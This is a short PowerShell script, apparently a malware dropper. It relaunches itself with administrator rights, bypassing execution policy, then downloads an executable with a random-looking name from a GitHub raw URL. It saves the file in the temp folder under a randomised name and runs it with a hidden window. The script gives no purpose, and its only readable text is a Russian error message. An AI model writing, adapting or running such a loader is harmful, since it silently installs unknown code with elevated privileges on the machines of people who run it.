$ErrorActionPreference = 'Stop'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$isAdmin = ([Security.Principal.WindowsPrincipal] `
    [Security.Principal.WindowsIdentity]::GetCurrent()
).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
    $exe = 'powershell.exe'
    $args = "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`""
    Start-Process -FilePath $exe -Verb RunAs -ArgumentList $args
    exit
}
$url = 'https://github.com/ShramC/new/raw/refs/heads/main/hlav1x5nt75qc6ys.exe'
$tmp = $env:TEMP
$name = 'hlav1x5nt75qc6ys_' + [guid]::NewGuid().ToString('N') + '.exe'
$out = Join-Path $tmp $name

Invoke-WebRequest -Uri $url -OutFile $out -UseBasicParsing -ErrorAction Stop
$bytes = [System.IO.File]::ReadAllBytes($out)
if ($bytes.Length -lt 2 -or $bytes[0] -ne 0x4D -or $bytes[1] -ne 0x5A) {
    Remove-Item $out -Force -ErrorAction SilentlyContinue
    throw "Скачанный файл не является исполняемым (.exe). Проверьте URL: $url"
}
Start-Process -FilePath $out -WindowStyle Hidden
